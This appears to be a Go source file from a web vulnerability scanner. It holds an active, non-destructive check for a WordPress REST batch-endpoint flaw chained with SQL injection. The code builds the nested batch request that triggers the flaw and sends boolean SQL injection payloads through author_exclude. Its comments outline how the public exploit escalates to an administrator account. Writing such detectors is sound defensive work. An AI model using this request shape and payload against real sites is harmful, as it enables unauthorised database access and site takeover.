package apps

import (
	"bytes"
	"context"
	"encoding/json"
	"net/http"
	"net/url"
	"slices"
	"strconv"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/internal/software"
	"github.com/adcaudill/yawast2/internal/stack"
	"github.com/adcaudill/yawast2/internal/versions"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(WP2Shell{}) }

const ruleWP2Shell = "app.wordpress.cve-2026-63030"

// WP2Shell checks WordPress for wp2shell: the REST API's batch endpoint
// (CVE-2026-63030, 6.9.0-6.9.4 and 7.0.0-7.0.1) skips a sub-request whose
// path doesn't parse when it matches handlers, so each later sub-request
// runs with the next one's handler, after its parameters were validated
// against its own route. Nested, that lets an unauthenticated visitor give
// the posts collection a string author_exclude, which WP_Query
// concatenates into SQL (CVE-2026-60137). The public exploit goes on to
// forge rows that make a request run as an administrator, and creates one.
//
// The check proves both without changing anything, in a nested batch of
// [an unparsable path, GET /wp/v2/posts/<an ID no post has>, GET
// /wp/v2/posts]:
//
//  1. the misalignment: the request for the missing post answers with the
//     posts list (the next request's handler) instead of "invalid ID";
//  2. the injection: author_exclude closes the NOT IN list, adds a
//     condition, and reopens it ("0) AND (n=n) AND post_author NOT IN (0"),
//     so the rest of the query, published posts only, is untouched: the
//     list for a true condition, none for a false one, twice.
//
// Fixed versions answer the outer request with its own handler (creating
// a post, refused). Before 6.9, a path that doesn't parse crashes the batch
// handler with a PHP fatal error, so the check sends nothing unless the
// site shows WordPress 6.9 or later: its version, or (with the version
// hidden) the Abilities API's REST namespace, new in 6.9. Validated in
// test/labs/wp2shell.
type WP2Shell struct{}

func (WP2Shell) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.wordpress.wp2shell",
		Name: "WordPress wp2shell (CVE-2026-63030, CVE-2026-60137)",
		Description: "On WordPress 6.9 and later, sends a nested REST batch request showing whether a sub-request " +
			"runs with another route's handler, and whether author_exclude then reaches SQL (a condition that " +
			"only selects). Changes nothing.",
		Phase:         engine.PhaseActive,
		Requires:      []engine.Requirement{stack.Needs(stack.Language, "php")},
		Affects:       []engine.Affected{{Product: "wordpress", Versions: []string{"6.9 - 6.9.4", "7.0 - 7.0.1"}}},
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "wordpress", "rce", "injection"},
		Rules:         []string{ruleWP2Shell},
	}
}

// wp69 is the first release with the batch misalignment (and the first
// that doesn't crash on an unparsable path).
var wp69, _ = versions.ParseVersion("6.9")

// wordpressVersion is the version the collected pages under base show,
// or "".
func wordpressVersion(env *engine.Env, base *url.URL) string {
	for _, ex := range pages(env) {
		if !strings.HasPrefix(ex.Request.URL.Path, base.Path) && ex.Request.URL.Path+"/" != base.Path {
			continue
		}
		for _, d := range software.Identify(ex) {
			if d.Product == "wordpress" && d.Version != "" {
				return d.Version
			}
		}
	}
	return ""
}

// restIndex fetches the REST API's index, with pretty permalinks or
// without, and returns its namespaces and the batch endpoint's URL in the
// same form.
func restIndex(ctx context.Context, env *engine.Env, base *url.URL) ([]string, *url.URL) {
	for _, form := range []struct{ index, batch *url.URL }{
		{base.ResolveReference(&url.URL{Path: "wp-json/"}), base.ResolveReference(&url.URL{Path: "wp-json/batch/v1"})},
		{base.ResolveReference(&url.URL{RawQuery: "rest_route=/"}), base.ResolveReference(&url.URL{RawQuery: "rest_route=/batch/v1"})},
	} {
		ex, err := env.HTTP.Get(ctx, form.index.String())
		if err != nil || ex.Response.StatusCode != http.StatusOK {
			continue
		}
		var idx struct {
			Namespaces []string `json:"namespaces"`
		}
		if json.Unmarshal(ex.Body, &idx) == nil && slices.Contains(idx.Namespaces, "wp/v2") {
			return idx.Namespaces, form.batch
		}
	}
	return nil, nil
}

func (WP2Shell) Run(ctx context.Context, env *engine.Env) error {
	for _, base := range wordpressBases(env) {
		if err := ctx.Err(); err != nil {
			return err
		}
		testWP2Shell(ctx, env, base)
	}
	return nil
}

func testWP2Shell(ctx context.Context, env *engine.Env, base *url.URL) {
	version := wordpressVersion(env, base)
	if v, ok := versions.ParseVersion(version); ok && versions.Compare(v, wp69) < 0 {
		return // before the batch misalignment; the probe would crash it
	}
	namespaces, batchURL := restIndex(ctx, env, base)
	if batchURL == nil {
		return
	}
	if version == "" && !slices.Contains(namespaces, "wp-abilities/v1") {
		env.Note("wp2shell (CVE-2026-63030) was not tested at " + base.String() + ": the WordPress version is hidden " +
			"and the REST API doesn't show 6.9 or later (before 6.9, the probe would crash the batch endpoint)")
		return
	}

	missing := strconv.Itoa(inject.Number(900000000, 999999999))
	confused, ex := wpBatch(ctx, env, batchURL, missing, "")
	if !confused || ex == nil {
		return
	}
	data := map[string]string{"batch_endpoint": batchURL.String(), "misaligned": "GET /wp/v2/posts/" + missing +
		" answered with the posts list (the next sub-request's handler)"}
	if version != "" {
		data["version"] = version
	}
	payload := ""
	sqlConfirmed := true
	for range 2 {
		a, b := inject.Number(100, 999), inject.Number(100, 999)
		for b == a {
			b = inject.Number(100, 999)
		}
		cond := func(x, y int) string {
			return "0) AND (" + strconv.Itoa(x) + "=" + strconv.Itoa(y) + ") AND post_author NOT IN (0"
		}
		tOK, tEx := wpBatchCount(ctx, env, batchURL, missing, cond(a, a))
		fOK, fEx := wpBatchCount(ctx, env, batchURL, missing, cond(a, b))
		if tOK <= 0 || fOK != 0 || tEx == nil || fEx == nil {
			sqlConfirmed = false
			break
		}
		payload, ex = cond(a, a)+"  /  "+cond(a, b), fEx
	}
	conf := finding.ConfidenceCertain
	if sqlConfirmed {
		data["sql_injection"] = "author_exclude reached SQL: a true condition listed the published posts, a false one none, twice"
	} else {
		// The misalignment alone is CVE-2026-63030; the injection needs a
		// published post to show.
		conf = finding.ConfidenceFirm
		data["sql_injection"] = "not confirmed (it shows only with a published post to list)"
	}
	ev := ex.Evidence()
	ev.Payload = payload
	ev.Data = data
	env.Emit(finding.Finding{
		RuleID: ruleWP2Shell, Confidence: conf,
		Location: finding.Location{URL: batchURL.String(), Method: http.MethodPost, Parameter: "author_exclude"},
		Evidence: ev,
	})
}

// wpBatchBody is the nested batch: the outer request's middle sub-request
// (creating a post, carrying a batch of its own) runs with the batch
// handler, and in that inner batch, the request for post <id> runs with the
// posts list's handler, with query (author_exclude) as its parameters.
func wpBatchBody(id, authorExclude string) []byte {
	path := "/wp/v2/posts/" + id
	if authorExclude != "" {
		path += "?" + url.Values{"author_exclude": {authorExclude}}.Encode()
	}
	type sub struct {
		Method string `json:"method"`
		Path   string `json:"path"`
		Body   any    `json:"body,omitempty"`
	}
	inner := []sub{{"POST", "///", nil}, {"GET", path, nil}, {"GET", "/wp/v2/posts", nil}}
	outer := map[string][]sub{"requests": {
		{"POST", "///", nil},
		{"POST", "/wp/v2/posts", map[string]any{"requests": inner}},
		{"POST", "/batch/v1", map[string]any{"requests": []sub{}}},
	}}
	b, _ := json.Marshal(outer)
	return b
}

// wpInner returns the inner batch's answer to the request for the missing
// post: its status and body.
func wpInner(ex *httpx.Exchange) (int, json.RawMessage) {
	var outer struct {
		Responses []struct {
			Body struct {
				Responses []struct {
					Status int             `json:"status"`
					Body   json.RawMessage `json:"body"`
				} `json:"responses"`
			} `json:"body"`
		} `json:"responses"`
	}
	if ex.Response.StatusCode != http.StatusMultiStatus || json.Unmarshal(ex.Body, &outer) != nil ||
		len(outer.Responses) < 2 || len(outer.Responses[1].Body.Responses) < 2 {
		return 0, nil
	}
	r := outer.Responses[1].Body.Responses[1]
	return r.Status, r.Body
}

func wpSend(ctx context.Context, env *engine.Env, batchURL *url.URL, id, authorExclude string) *httpx.Exchange {
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, batchURL.String(), bytes.NewReader(wpBatchBody(id, authorExclude)))
	if err != nil {
		return nil
	}
	req.Header.Set("Content-Type", "application/json")
	ex, err := env.HTTP.Do(req)
	if err != nil {
		return nil
	}
	return ex
}

// wpBatch reports whether the request for the missing post was answered by
// the posts list's handler (a JSON array, where its own answers 404).
func wpBatch(ctx context.Context, env *engine.Env, batchURL *url.URL, id, authorExclude string) (bool, *httpx.Exchange) {
	ex := wpSend(ctx, env, batchURL, id, authorExclude)
	if ex == nil {
		return false, nil
	}
	status, body := wpInner(ex)
	var list []json.RawMessage
	return status == http.StatusOK && json.Unmarshal(body, &list) == nil, ex
}

// wpBatchCount returns how many posts the misaligned request listed, or -1
// if it didn't answer with a list.
func wpBatchCount(ctx context.Context, env *engine.Env, batchURL *url.URL, id, authorExclude string) (int, *httpx.Exchange) {
	ex := wpSend(ctx, env, batchURL, id, authorExclude)
	if ex == nil {
		return -1, nil
	}
	status, body := wpInner(ex)
	var list []json.RawMessage
	if status != http.StatusOK || json.Unmarshal(body, &list) != nil {
		return -1, ex
	}
	return len(list), ex
}
